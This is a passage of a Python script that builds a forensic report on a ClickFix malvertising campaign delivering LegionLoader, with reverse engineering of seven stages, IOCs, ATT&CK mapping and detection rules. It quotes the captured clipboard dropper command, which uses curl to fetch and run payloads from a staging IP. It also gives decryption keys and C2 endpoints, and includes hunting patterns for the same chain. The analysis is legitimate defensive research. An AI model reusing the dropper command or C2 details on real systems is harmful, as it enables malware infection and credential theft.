               "Figure 3 (EVD-01): Genuine FLARE-VM interactive Chrome capture of framextv[.]app at 2026-12-19 10:33:02 UTC (17:33:02 UTC+7) loading Ad-Maven TDS scripts in the background.", width_in=5.9)
    add_figure(doc, f"{PUB}/evidence_screenshots/EVD-02_admaven_popunder_click_annotated.png",
               "Figure 4 (EVD-02): Post-click Ad-Maven popunder redirection at 10:33:17 UTC initiating the 4-hop TDS chain (werefilledwit[.]org -> tcliktrc[.]online -> mangatrafficpro[.]pics -> otakumediaconsult[.]bond).", width_in=5.9)
    add_figure(doc, f"{PUB}/evidence_screenshots/EVD-03_clickfix_fake_cloudflare_lure_annotated.png",
               "Figure 5 (EVD-03): Spoofed Cloudflare Turnstile ClickFix landing page on 8v1mow.otakumediaconsult[.]bond/?nIShKtsfcU63S (fake Ray ID v13mjcggvch28y8o) at 10:33:21 UTC.", width_in=5.9)

    add_h2(doc, "5.1 Server-Side Gated TinyGo WebAssembly Architecture (Phase 12 RE)")
    add_p(doc,
        "Decompression of the zstd HTTP/2 ClickFix landing page (542,870 B) uncovered three Base64-embedded JavaScript modules: "
        "(1) html_blob_0.js (7,137 B, TinyGo WASM globalThis.fs shim); (2) html_blob_1.js (383,872 B) containing the embedded TinyGo WebAssembly binary "
        "clickfix_inner_1_0.wasm (287,717 B, SHA-256 bc19bea63da3df73ee58f97eb3beb22a5d0e72fb2c82aa1a8e99f513284d0d62, compiled with TinyGo / clang 22.1.4) "
        "implementing main.calcHash (HMAC-SHA2-256 anti-bot validation); and (3) html_blob_2.js (15,409 B), which orchestrates dual browser fingerprinting "
        "(FingerprintJS /assets/f.js + ThumbmarkJS /assets/t.js + navigator fallback) and dual-stack IPv4/IPv6 public IP lookups (icanhazip.com, ident.me, "
        "tnedi.me, whatismyip.akamai.com, ipecho.net/plain, seeip.org). Telemetry is POSTed to / with the URL token (?nIShKtsfcU63S), proving OS filtering, "
        "geofencing, and command release are dynamically enforced server-side. The exact 222-byte command captured from the Windows clipboard was:"
    )
    add_code_block(doc,
        'set "__VS_WIN_64BIT=true"& set s=rl& set w=cu& cd %tmp%&& call %w%%s% -sLo %tmp%\\tak.txt 1578783670/58?h2p4ME&& '
        'call %w%%s% -sLo %tmp%\\J68.ps1 1578783670/59?h2p4ME&& for /f "delim%SystemRoot:~-1,1%=" %i in (tak.txt) do %i',
        title="Captured 222-Byte ClickFix Clipboard Command (browser/clipboard_captured.txt)"
    )

    # =========================================================================
    # SECTION 6: 7-STAGE MALWARE REVERSE ENGINEERING & CRYPTOGRAPHY
    # =========================================================================
    add_h1(doc, "6. Multi-Stage Malware Reverse Engineering (Stages 1 through 7)")
    add_p(doc,
        "Every obfuscation, packing, and encryption layer from the clipboard command down to the final LegionLoader PE64 and its embedded Stage-7 Chrome ABE "
        "shellcode was statically unpacked and deterministically verified via standalone Python scripts (re_unpack_all_stages.py and re_stage6_decryptor.py)."
    )

    add_styled_table(doc, ["Stage", "Artifact & Size", "Protection / Cryptographic Layer", "Key Offsets, Keys & Verified Output"], [
        ["Stage-1a", "tak.txt (49 B)", "CMD variable slicing (%w%%s% = curl, %SystemRoot:~-1,1% = s) + Decimal IP 1578783670", "Decodes to 94.26.83[.]182 (AS207043, Caddy/Go); content: powershell.exe -w h -nop -ep bypass -File J68.ps1"],
        ["Stage-1b", "J68.ps1 (592,016 B)", "16-word dictionary nibble substitution + CreateDelegate([Func[string, scriptblock]])", "Decodes via [Array]::IndexOf + (-shl 4) -bor to 24,844 B Stage-2 (captured verbatim in PS EID 4104)"],
        ["Stage-2", "stage2_decoded.ps1 (24,844 B)", "Negative integer-offset arrays + WPF CloudTrust Auth decoy + Add-Type KF4771 + AES-256-CBC", "Fetches http://94.26.83[.]182/yrjrs/trjtr.bba; Key B64 ugb+FsJPyDLspYq+5ej6nRU9EUNuv48Up14FNcrseWE=; IV=trjtr[:16]"],
        ["Stage-3", "stage3_decrypted.bin (8,327,760 B)", "x64 PIC stub (0x0..0xe49): PEB walk, CRC32 API hashing (0xEDB88320), 32-round XTEA (0xc3a)", "XTEA 128-bit key @ 0x8d: dc1e54ccf5b840a5279c625c67a14fe0; decrypts 0x7f0400 B @ 0xe50 -> Stage-4"],
        ["Stage-4", "stage4_unpacked.exe (8,324,096 B)", "MinGW-w64 PE64 (Routine Viewer Pro / Schemafresh Logic), 7.7 MB bloated .text, 2 TLS callbacks, 37-state dispatcher, Halo's Gate RWX stub, Threadpool trampoline", "Trampoline 0x14004cb70 (48 ff e2 = jmp rdx); Phase 13 Vol3 malfind uncovered auxiliary 8 KB RWX stub @ 0x27b9e6a0000 checking 4c 8b d1 b8 (NTDLL EDR hook check)"],
        ["Stage-5", "stage5_rdx_*.bin (569,344 B)", "Reflective PE shellcode: VMware SVGA Anti-VM (0x8961f) + CryptoAPI CALG_AES_256 (0x6610) + full byte reversal (flags=0x3)", "Queries HKLM\\...\\PCI\\VEN_15AD&DEV_0405...\\HardwareID; Key 524de378...0449, IV 534b1ca2...82e7 on 0x7a410 B @ 0x4d -> reversed -> Stage-6"],
        ["Stage-6", "stage6_final_malware.exe (500,736 B)", "LegionLoader (Satacom / CurlyGate) MSVC PE64 (CompileTS 2026-12-14 21:46:41 UTC); RC4 (0x140037ca0) with opaque predicates (0x8888/0x74747) + SHA-256 (0x140038420)", "Refuted capa HC-128 FP (SHA-256 sigma0/sigma1); C2 RC4 key @ 0x140076490 (31 B); 20 config strings decrypted (goldeneggnovato.com, nfront.php, nback.php, Vivaldi 5.3 UA, Svie24xHm5.png, jaw9Bytr4W.png)"],
        ["Stage-7", "stage7_chrome_abe_shellcode.bin (6,640 B)", "Embedded PIC x64 shellcode @ 0x140073c40 encrypted with custom 48-round 64-bit Feistel cipher (0x140038300)", "Key @ 0x140073c28 (01579a9a8e53e206465e9fc8745625b2); targets Google Chrome ONLY: IElevator CLSID {708860E0-...} @ 0xe5, IID v1 {463ABECF-...} @ 0x105, IID v2 {1BF5208B-...} UTF-16LE, \\\\.\\pipe\\<GUID> SDDL D:(A;;GA;;;WD)"],
    ], col_widths=[0.7, 1.25, 2.05, 2.77], font_size=7.6)

    add_figure(doc, f"{PUB}/evidence_screenshots/EVD-04_run1_cloudtrust_wpf_decoy_annotated.png",
               "Figure 6 (EVD-04): Genuine Run-1 desktop capture of Stage-2 WPF decoy window CloudTrust Auth ('Cloudflare — Verifying you are human', #F38020) masking hidden PowerShell.", width_in=5.8)

    add_h2(doc, "6.1 Stage-6 Live C2 Beacon Decryption & Epistemic Refutation of capa HC-128 False Positive")
    add_p(doc,
        "During initial static triage, capa flagged 'encrypt data using HC-128 (C0027.006)'. Manual x64 disassembly of 0x140038420 proved this was a heuristic false positive: "
        "0x140038420 references the FIPS 180-4 SHA-256 round constant table K[0..63] at 0x1400771c0 (0x428a2f98...) and implements standard SHA-256 sigma0/sigma1 bit-shifts "
        "(7/18/3 and 17/19/10), which HC-128 shares. No HC-128 P/Q tables exist in the binary. Actual C2 and config encryption is standard RC4 (0x140037ca0) wrapped in dead-code "
        "opaque predicates (0x8888 / 0x74747) calling 296 junk KERNEL32 imports (while real APIs dispatch via function-pointer table 0x140078b58). Applying the 31-byte RC4 key at "
        "0x140076490 (10dda87d124c6c60368b7b814dad0279c3c7f03e86d58df8d9458523b24ea1) to the 140-byte live beacon captured by FakeNet-NG (POST /nfront.php) yielded exact JSON plaintext:"
    )
    add_code_block(doc,
        'POST /nfront.php HTTP/1.1\n'
        'Host: goldeneggnovato.com | Content-Length: 188 | WinHTTP JA3: a0e9f5d64349fb13191bc781f81f42e1\n'
        'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.0.0 Safari/537.36 Vivaldi/5.3.2679.68\n\n'
        '--- Verbatim RC4-Decrypted Beacon Plaintext (140 Bytes, Key @ 0x140076490) ---\n'
        '{\n'
        '    "44EFF14D": "Windows 10.0.19045",\n'
        '    "23811AAC": "C7070664",\n'
        '    "34585126": 3639706137,\n'
        '    "998012F2": "0",\n'
        '    "A17BA684": false\n'
        '}',
        title="Captured Live Stage-6 LegionLoader Beacon & Verbatim RC4 Plaintext"
    )
    add_p(doc,
        "Disassembly of 0x140004220 -> 0x14000424a -> 0x14000427a further confirmed the server response pipeline (Base64 decode -> RC4 decrypt with key 0x140076490 -> JSON parse), "
        "explaining why FakeNet-NG's non-RC4 dummy HTML triggered an unhandled 0xC0000005 access violation (WerFault.exe PIDs 4240, 6424)."
    )

    # =========================================================================
    # SECTION 7: COMPREHENSIVE HOST, DISK, NETWORK & MEMORY FORENSICS
    # =========================================================================
    add_h1(doc, "7. Comprehensive Forensic Findings (Host, Disk/NTFS, Network & Live RAM)")

    add_h2(doc, "7.1 Windows Event Logs, Process Monitor & Authentic Win+R RunMRU")
    add_bullet(doc, "Sysmon Operational (Run-1 & Run-3b): ",
        "Run-1 recorded cmd.exe (PID 4396) -> curl.exe (PIDs 6452, 472) -> powershell.exe (PID 644) -> csc.exe (PID 996) -> cvtres.exe (PID 6480), FileCreate on J68.ps1/0vuvzfdl.dll/0vuvzfdl.cmdline, "
        "and raw-IP TCP/80 connection to 94.26.83[.]182:80 (EID 3). Run-3b (Shell.Application.FileRun()) proved authentic enterprise Win+R lineage: "
        "C:\\Windows\\explorer.exe (PPID 4348) -> cmd.exe (PID 2740, 12:38:13.881 UTC) -> curl.exe (PID 5208, 12:38:14.051 UTC) and populated "
        "HKU\\S-1-5-21-1173231527-3445081388-160165224-1000\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU (a = cmd /c set \"__VS_WIN_64BIT=true\"...\\1, MRUList = a).")
    add_bullet(doc, "PowerShell Operational EID 4104: ",
        "Logged J68.ps1 (41 fragments, 11:09:20.893 UTC), the complete 24,844-byte decoded Stage-2 script Oaiajfwnvn (2 fragments, 11:09:21.690 UTC), and WPF DispatcherTimer blocks (11:09:22.632 UTC).")
    add_bullet(doc, "Process Monitor Anti-VM Proof & SYSTEM Hive BAM: ",
        "run1_procmon.csv proved powershell.exe (PID 644) queried HKLM\\System\\CurrentControlSet\\Enum\\PCI\\VEN_15AD&DEV_0405&SUBSYS_040515AD&REV_00\\3&61aaa01&0&78\\HardwareID "
        "at 11:09:33.310 UTC and exited with status 0 at 11:09:35.661 UTC. SYSTEM hive BAM independently corroborated cmd.exe execution at 2026-12-19 11:09:35 UTC.")

    add_h2(doc, "7.2 Raw NTFS $MFT Anti-Timestomping & $UsnJrnl:$J Ephemeral File Recovery")
    add_p(doc,
        "Raw NTFS volume acquisition (\\\\.\\C:) from clickfix-post-detonation recovered the complete 355,467,264-byte $MFT (347,136 records, 2 data runs) and 190,857 NTFS $UsnJrnl:$J "
        "records (USN Journal ID 0x01dc10618bd280ab). Comparison of $STANDARD_INFORMATION versus $FILE_NAME proved zero timestomping, while $UsnJrnl:$J recovered the full sub-second "
        "creation-and-deletion lifecycle of all ephemeral Add-Type compiler artifacts:"
    )
    add_styled_table(doc, ["Artifact Source", "Record / USN", "Filename", "Timestamp (UTC)", "Forensic Proof"], [
        ["Raw $MFT (Run-1)", "MFT#112197", "tak.txt", "2026-12-19 11:09:19.383", "$SI Created == $FN Created [NO_TIMESTOMP] (InUse=True)"],
        ["Raw $MFT (Run-1)", "MFT#112198", "J68.ps1", "2026-12-19 11:09:19.430", "$SI Created == $FN Created [NO_TIMESTOMP] (InUse=True)"],
        ["$UsnJrnl:$J (Run-1)", "USN 279814144–279817096", "0vuvzfdl.0.cs", "2026-12-19 11:09:26", "File create -> Data extend -> 0x80000200 File delete | Close (C# KF4771 source)"],
        ["$UsnJrnl:$J (Run-1)", "USN 279814408–279817272", "0vuvzfdl.dll & .cmdline", "2026-12-19 11:09:26", "File create -> Data overwrite (compiled PE) -> 0x80000200 File delete | Close"],
        ["$UsnJrnl:$J (Run-1)", "USN 279815136–279816512", "CSCB597...TMP & RES7922.tmp", "2026-12-19 11:09:26", "csc.exe / cvtres.exe intermediate compilation files created & deleted in <1s"],
    ], col_widths=[1.2, 1.25, 1.3, 1.2, 1.82], font_size=7.9)

    add_h2(doc, "7.3 Decompressed Prefetch (pyscca), SRUDB.dat (dissect.esedb), & ShimCache")
    add_bullet(doc, "Windows 10 Prefetch (pyscca): ",
        "In baseline FLARE-VM, SysMain was set to Manual (Start = 3), pausing Prefetch updates after 2025-08-18. Enabling SysMain in Run-3b generated 22 fresh 2026-12-19 .pf files: "
        "decompression of CURL.EXE-669CD8D3.pf (ver=30, run_count=1, 12:38:14.044 UTC) explicitly revealed \\USERS\\FT\\APPDATA\\LOCAL\\TEMP\\TAK.TXT, while CMD.EXE-0BD30981.pf (run_count=3) "
        "referenced CURL.EXE and WINR_MARKER.TXT.")
    add_bullet(doc, "SRUDB.dat & ShimCache: ",
        "dissect.esedb parsed 455 SruDbIdMapTable entries, 137 NetDataUsage rows (confirming powershell.exe network traffic: 23,050/52,396/26,706 B sent and 1,014,963/3,771,364/829,841 B received), "
        "and 555 AppResourceUsage rows. SYSTEM hive ShimCache (AppCompatCache) yielded 777 parsed entries (Sysmon64, Chrome, csc.exe, cvtres.exe, powershell.exe, cmd.exe).")

    add_h2(doc, "7.4 Volatility 3 Memory Forensics (Run-1, Run-2 & Phase 13 Live RWX Capture)")
    add_bullet(doc, "Run-1 (flare-Snapshot11.vmem, windows.psscan): ",
        "Recovered terminated ephemeral compiler EPROCESS objects csc.exe (PID 996, PPID 644, 0x898ede374080, 11:09:26 UTC) and cvtres.exe (PID 6480, PPID 996, 0x898ede9af080, 11:09:26 UTC).")
    add_bullet(doc, "Run-2 (flare-Snapshot12.vmem, windows.netscan): ",
        "Confirmed FakeNet-NG (fakenet.exe PID 1600) bound to UDP/53, TCP/80, and TCP/443, verifying full C2 containment.")
    add_bullet(doc, "Phase 13 Live Active RWX Capture (flare-Snapshot13.vmem, windows.malware.malfind --pid 6704 --dump): ",
        "Directly caught TWO live unbacked PAGE_EXECUTE_READWRITE VADs inside stage4_unpacked.exe (PID 6704): "
        "(1) 0x27b9e6b0000–0x27b9e73afff (139 pages = 569,344 B) dumped bit-for-bit identically to Stage-5 (SHA-256 b4019f735ab09c50ed1f6d9998bd5c4b41700bd9cd19e168efc35c56a0b0943b) "
        "and matched live by YARA rule ClickFix_Stage5_AntiVM_AES256_ByteReverse_Shellcode; and (2) 0x27b9e6a0000–0x27b9e6a1fff (2 pages = 8,192 B, SHA-256 c3cebbbcaee3061e...) "
        "implementing Halo's Gate NTDLL hook checking (4c 8b d1 b8 = mov r10, rcx; mov eax, SSN).")

    # =========================================================================
    # SECTION 8: MITRE ATT&CK 12-TACTIC BREAKDOWN
    # =========================================================================
    add_h1(doc, "8. MITRE ATT&CK Enterprise Tactical Breakdown (All 12 Tactics)")
    add_figure(doc, f"{PUB}/visuals/mitre_attack_matrix.png",
               "Figure 7: MITRE ATT&CK Enterprise Matrix (Validated Observed Techniques Exclusively; speculative and static-only capabilities excluded from the confirmed Navigator JSON layer).", width_in=6.45)

    add_styled_table(doc, ["ATT&CK Tactic", "Confirmed Observed Techniques", "Evidence / Static-Only Limitations"], [
        ["1. Initial Access", "T1189 (Drive-by Compromise)", "Observed (EVD-01/02): framextv[.]app Ad-Maven 4-hop TDS -> ClickFix lure."],
        ["2. Execution", "T1204.004, T1059.003, T1059.001", "Observed (EVD-03/05/06 + Run-3b): Win+R clipboard hijack -> explorer.exe -> cmd.exe -> hidden powershell.exe."],
        ["3. Persistence", "Not Observed Dynamically", "Zero Run/RunOnce/SchTasks written under FakeNet containment. Static-only: RunOnce string in Stage-6 (T1547.001, excluded from confirmed layer)."],
        ["4. Privilege Escalation", "Not Observed", "All victim processes remained in medium-integrity user context (DESKTOP-HS743MH\\ft)."],
        ["5. Defense Evasion", "T1027.010, T1027.004, T1027.001/.002, T1140, T1620, T1564.003, T1497.001, T1036.005 (+ T1106 Halo's Gate)", "Observed: CMD slicing/decimal IP, nibble PS, Add-Type csc.exe, 7.7 MB bloat, WPF CloudTrust Auth, Stage-5 VMware SVGA check, live RWX Halo's Gate 4c 8b d1 b8. Static-only: AMSI bypass (T1562.001), hollowing (T1055.012), msiexec (T1218.007)."],
        ["6. Credential Access", "Not Observed Dynamically", "Static-only verified capability: Stage-7 Google Chrome ABE COM IElevator bypass shellcode (T1555.003, excluded from confirmed layer)."],
        ["7. Discovery", "T1082 (System Information Discovery)", "Observed in decrypted Stage-6 C2 JSON (Windows 10.0.19045 + host ID). Static-only: T1614.001 (GetSystemDefaultUILanguage)."],
        ["8. Lateral Movement", "Not Observed", "Single-host isolated lab without AD domain or peer hosts."],
        ["9. Collection", "Not Observed Dynamically", "No data staging or browser database reads occurred before Stage-6 crash."],
        ["10. Command & Control", "T1105, T1071.001, T1573.001", "Observed: raw-IP HTTP staging (94.26.83[.]182) + Stage-6 HTTPS POST /nfront.php to goldeneggnovato[.]com with RC4 encryption & WinHTTP JA3."],
        ["11. Exfiltration", "Not Observed Dynamically", "Static config revealed secondary URI /nback.php; not triggered under containment."],
        ["12. Impact", "Not Observed", "No encryption, shadow copy deletion, or destructive actions observed."],
    ], col_widths=[1.25, 1.95, 3.57], font_size=7.9)

    # =========================================================================
    # SECTION 9: ATOMIC & COMPUTED IOCS + PASSIVE OSINT CLUSTERS
    # =========================================================================
    add_h1(doc, "9. Atomic & Computed Indicators + Passive OSINT Cluster Pivots")
    add_p(doc,
        "Shared CDN infrastructure (Cloudflare proxy IPs 104.21.43[.]247 / 172.67.190[.]168 and Amazon CloudFront d7oc8z3lu6svo.cloudfront[.]net with 432 urlscan hits) "
        "must NOT be blocked by IP alone. Passive OSINT pivoting in Phase 13 uncovered two additional co-hosted domains on C2 IP 45.155.69[.]216 (tophelmetcams[.]com and "
        "cantrimbaskets[.]com) and three sibling ClickFix subdomains on otakumediaconsult[.]bond (6gr5, cfha, xbaviz)."
    )

    add_styled_table(doc, ["Indicator (Defanged)", "Type / Cat", "Component & Source", "Confidence & FP Notes"], [
        ["goldeneggnovato[.]com", "Domain (Atomic)", "Stage-6 LegionLoader C2 (/nfront.php, /nback.php) [Observed]", "High | Dedicated C2; near-zero FP."],
        ["45.155.69[.]216", "IPv4 (Atomic)", "Active C2 VPS (NL-PSB-HOSTING / Nginx) [Passive DNS]", "High | Co-hosted with tophelmetcams[.]com & cantrimbaskets[.]com."],
        ["tophelmetcams[.]com, cantrimbaskets[.]com", "Domain (Atomic)", "Co-hosted domains on C2 IP 45.155.69[.]216 [Shodan/urlscan TI]", "Medium (TI Pivot) | Threat-hunting pivots sharing exact C2 VPS."],
        ["94.26.83[.]182 (1578783670)", "IPv4 (Atomic)", "Stage-1 & Stage-3 Server (AS207043, Caddy/Go) [Observed]", "High | Dedicated staging server; low FP."],
        ["8v1mow.otakumediaconsult[.]bond", "FQDN (Atomic)", "ClickFix Fake Cloudflare Lure [Observed]", "High | Sibling TI subdomains: 6gr5, cfha, xbaviz.otakumediaconsult[.]bond."],
        ["mangatrafficpro[.]pics, tcliktrc[.]online", "Domain (Atomic)", "ClickFix JS XOR (uWv8jXtaPqA5NJDddE38) & HTTP 307 TDS [Observed]", "High | Dedicated malvertising redirectors."],
        ["framextv[.]app (mirror: framextv[.]xyz)", "Domain (Atomic)", "Entry streaming site (OVH edges 51.79.84[.]18, 57.129.186[.]224) [Obs+TI]", "High | Do NOT block Cloudflare proxy IPs 104.21.43[.]247 / 172.67.190[.]168."],
        ["Vivaldi/5.3.2679.68 (Chrome/114.0.0.0)", "User-Agent (Atomic)", "Hardcoded Stage-6 WinHTTP UA [Observed]", "High | Zero FP paired with /nfront.php or WinHTTP JA3."],
        ["Svie24xHm5.png, jaw9Bytr4W.png", "Filename (Atomic)", "Decrypted Stage-6 config masqueraded filenames [Observed]", "High | Campaign-specific random names."],
        ["a0e9f5d64349fb13191bc781f81f42e1", "JA3 (Computed)", "Stage-6 WinHTTP TLS ClientHello (s6_dynamic.pcapng) [Observed]", "Contextual | HIGH FP alone (Win10 Schannel); HIGH-FIDELITY with Vivaldi UA."],
        ["63256d30bae07111b89ce4f97479f39ead4cb7911cd0ff836b770f247f33ec07", "SHA256 (Computed)", "Stage-6 LegionLoader PE64 (500,736 B; Imphash 0d510bb2bec6e3064190bb36b9ec0ba7)", "High | MD5 bd425a2766a72c154303deee2453c29f."],
        ["c318d3e2460fe620db1b618a50067336ec5af3657f3e15fe6b07654cfaed236d", "SHA256 (Computed)", "Stage-7 Chrome ABE Shellcode (6,640 B; MD5 f948adaa54e4625da176626cb45003c1)", "High | Embedded @ 0x140073c40 (Feistel 48-round)."],
        ["b4019f735ab09c50ed1f6d9998bd5c4b41700bd9cd19e168efc35c56a0b0943b", "SHA256 (Computed)", "Stage-5 Anti-VM Shellcode (569,344 B; matched live in Vol3 RAM dump)", "High | MD5 ab7d24c7907a6aa7ae997372cb4968a9."],
        ["fd0590cd5e1c3b206e93e739c258dd7bcd5a9606f2bce958d67e586c46d9111d", "SHA256 (Computed)", "Stage-4 MinGW Crypter (8,324,096 B; Imphash 791251b8bef78a001e6f932df4ccc24b)", "High | Halo's Gate RWX stub SHA256 c3cebbbcaee3061ec8a0b94716824961613d1caff8822f9959d212cfb2ea8f3f."],
        ["ce83e829305055ae763a68a3c67efd3b6ffd091fd4900b927b60853bf9dc8c78", "SHA256 (Computed)", "Stage-3 PIC XTEA Shellcode (8,327,760 B; encrypted trjtr.bba 477e29c0...)", "High | MD5 11314b5d5ca4d22a06705a7151c3a5d2."],
        ["bc9b92728a4afc61360c2b36eef1b04c003ddd4f7ebe2020ba77ee4feac1c9b6", "SHA256 (Computed)", "Stage-1b J68.ps1 (592,016 B; tak.txt e5b1eb9c...; Stage-2 4a74a0ba...)", "High | TinyGo WASM clickfix_inner_1_0.wasm bc19bea63da3df73ee58f97eb3beb22a5d0e72fb2c82aa1a8e99f513284d0d62."],
    ], col_widths=[2.05, 0.95, 1.95, 1.82], font_size=7.4)

    # =========================================================================
    # SECTION 10: DETECTION ENGINEERING & EMPIRICAL VALIDATION
    # =========================================================================
    add_h1(doc, "10. Detection Engineering, Validation & SOC Hunting Playbook")
    add_styled_table(doc, ["Detection Category", "Rule Set / Coverage", "Validation Status (Honest Verification)"], [
        ["YARA (7 Custom Rules)", "Stages 1–7 (ClickFix Nibble PS, WPF Decoy, PIC XTEA, MinGW Crypter, Stage-5 Anti-VM, Stage-6 LegionLoader, Stage-7 Chrome ABE)", "FULLY ENGINE-VERIFIED: 7/7 TP across samples, live RAM VAD match on Vol3 malfind dump, and 0 / 4,102 FP (0.000% in 4.94s) via yara64.exe on C:\\Windows\\System32."],
        ["Sigma (5 Custom Rules)", "Decimal-IP curl/CMD, PS 4104 Nibble/WPF, Hidden PS -> csc.exe, LegionLoader Vivaldi UA + /nfront.php, Stage-7 PNG drops", "YAML schema verified (5/5 PyYAML) & logic-verified against Run-1/2/3b EVTX & FakeNet; awaits prod SIEM deployment."],
        ["Network (Suricata 7 / Snort 3)", "6 proposed rules (sid:900121901–900121910): raw-IP HTTP 94.26.83[.]182, Vivaldi UA + /nfront.php, DNS/SNI goldeneggnovato + WinHTTP JA3", "PROPOSED — PCRE/syntax verified (6/6); NOT live-tested on Suricata/Snort binary (not installed on host)."],
        ["EDR / SIEM Hunting Queries", "5 CrowdStrike LogScale CQL, 5 Splunk SPL (raw + CIM), 5 Elastic KQL + 1 stateful EQL sequence rule", "Ready for immediate 30-day retrospective fleet hunting across CrowdStrike, Splunk ES, and Elastic Security."],
    ], col_widths=[1.4, 2.55, 2.82], font_size=8.2)

    add_code_block(doc,
        '# 1. CrowdStrike Falcon LogScale CQL — ClickFix explorer/cmd -> Decimal-IP curl -> Hidden PowerShell\n'
        '#event_simpleName=ProcessRollup2 | ImageFileName=/\\\\(cmd|curl|powershell)\\.exe$/i\n'
        '| ( (ImageFileName=/\\\\cmd\\.exe$/i AND CommandLine=/set\\s+.*call\\s+%.*for\\s+\\/f/i)\n'
        '    OR (ImageFileName=/\\\\curl\\.exe$/i AND CommandLine=/-s?Lo\\s+.*\\\\Temp\\\\.*\\b\\d{9,10}\\//i)\n'
        '    OR (ImageFileName=/\\\\powershell\\.exe$/i AND CommandLine=/-w\\s+h.*-ep\\s+bypass.*-File\\s+\\S+\\.ps1/i) )\n\n'
        '# 2. Elastic KQL — LegionLoader C2, Co-Hosted Cluster & Hardcoded Vivaldi UA\n'
        '(http.request.method: "POST" and url.path: ("*/nfront.php" or "*/nback.php") and user_agent.original: *"Vivaldi/5.3.2679.68"*)\n'
        'or dns.question.name: ("goldeneggnovato.com" or "tophelmetcams.com" or "cantrimbaskets.com" or "*.otakumediaconsult.bond")',
        title="Priority SOC Threat-Hunting Queries (CrowdStrike CQL & Elastic KQL)"
    )

    # =========================================================================
    # SECTION 11: RECOMMENDATIONS & DEFENSIVE COUNTERMEASURES
    # =========================================================================
    add_h1(doc, "11. Incident Response & Defensive Hardening (NIST 800-61r3, D3FEND & CIS v8)")
    add_styled_table(doc, ["Defensive Control / IR Action", "Technical Implementation", "MITRE D3FEND", "CIS Controls v8"], [
        ["Eliminate Win+R ClickFix Vector", "Deploy GPO/Intune HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Policies\\Explorer\\NoRun = 1 for standard non-IT users.", "D3-EAL", "CIS 2.5 / 4.1 (IG1/IG2)"],
        ["Restrict Scripting & Add-Type", "Enforce PowerShell Constrained Language Mode (CLM) via WDAC/AppLocker + Script Block Logging (4104); CrowdStrike IOA blocking explorer -> cmd/curl decimal IP.", "D3-SPP / D3-SBA", "CIS 2.7 / 8.5 (IG2/IG3)"],
        ["Block Malvertising & High-Risk TLDs", "Block pirate streaming categories, Newly Registered Domains (<30 days), and .bond/.pics/.online TLDs at DNS/SWG; deploy managed uBlock Origin via Chrome Enterprise.", "D3-DNSDL / D3-UDL", "CIS 9.2 / 9.3 (IG1/IG2)"],
        ["Block Raw-IP User Egress & JA3 Mismatch", "Alert/block user-context curl.exe/powershell.exe HTTP to raw public IPs; hunt Windows Schannel JA3 (a0e9f5d6...) paired with Chromium/Vivaldi UA.", "D3-OTF", "CIS 9.2 / 13.4 (IG2)"],
        ["Post-Compromise Bare-Metal Containment", "On any bare-metal host matching ClickFix/LegionLoader: immediately isolate host, revoke ALL Chrome cookies/OAuth/Entra/Okta sessions (Stage-7 Chrome ABE), reset credentials, and reimage.", "D3-EC / D3-PSA", "CIS 17.6 / 17.8 (IG1/IG2)"],
    ], col_widths=[1.55, 3.05, 1.0, 1.17], font_size=8.1)

    # =========================================================================
    # SECTION 12: EVIDENCE INVENTORY & RESIDUAL LIMITATIONS
    # =========================================================================
    add_h1(doc, "12. Evidence Package Index & Honest Residual Limitations")
    add_p(doc, "All investigation artifacts are preserved under <CASE_DIR>/ with ISO/IEC 27037 SHA-256 chain-of-custody manifests:")
    add_bullet(doc, "Forensic Lab Project (2.2 GB): ", "project_forensic_lab/ (compressed Run-1 & Run-2 .vmem.zst, EVTX, PCAP+SSLKEYLOG, Chrome SQLite, ProcMon, disk_triage, LAB_SCENARIO_BRIEF.md, WRITEUP_30_QUESTIONS_MASTER.md, SHA256SUMS.txt).")
    add_bullet(doc, "Reverse Engineering Lab Project (18 MB): ", "project_re_lab/ (samples_encrypted_pw_infected.7z password 'infected' covering Stages 1–7, re_unpack_all_stages.py, re_stage6_decryptor.py, dump_stage5_bp.py, YARA rules, RE_LAB_README.md).")
    add_bullet(doc, "The DFIR Report Publication Suite (v11): ", "publication_dfir_report_v11/ (PUBLICATION_DFIR_REPORT_CLICKFIX_LEGIONLOADER.md, 3 PNG graphics, 4 genuine annotated screenshots, detailed_forensic_timeline.csv, atomic_and_computed_iocs.csv, ATT&CK Navigator v4.5 JSON, Suricata/Sigma/YARA rules, QUALITY_CONTROL_AUDIT.md).")
    add_bullet(doc, "Phase 12 & Phase 13 Deep Closure Addenda: ", "gap_closure_phase12/ (raw $MFT 355 MB, authentic Win+R RunMRU, 22 fresh Prefetch files, TinyGo WASM, 0/4,102 System32 YARA benchmark) and gap_closure_phase13/ (live RWX .vmem.zst + Vol3 malfind dumps + Halo's Gate stub, 69 $UsnJrnl:$J records, pyscca Prefetch, SRUDB.dat, ShimCache, passive OSINT cluster).")
    add_p(doc,
        "Three inherent boundaries remain by design and outside local lab scope: (1) follow-on secondary payloads from live C2 goldeneggnovato[.]com/nfront.php were intentionally "
        "not retrieved to maintain air-gap containment; (2) live endpoint confirmation on the original bare-metal victim requires enterprise CrowdStrike/IdP tenant access; and "
        "(3) engine-level playback of proposed Suricata/Snort rules awaits deployment on a staging IDS sensor.",
        bold_prefix="Honest Residual Limitations: "
    )

    os.makedirs(OUT_DIR, exist_ok=True)
    doc.save(OUT_DOCX)
    sz = os.path.getsize(OUT_DOCX)
    h = hashlib.sha256(open(OUT_DOCX, "rb").read()).hexdigest()
    print(f"DOCX_GENERATED_OK: {OUT_DOCX}")
    print(f"SIZE={sz} bytes | SHA256={h}")


if __name__ == "__main__":
    build()
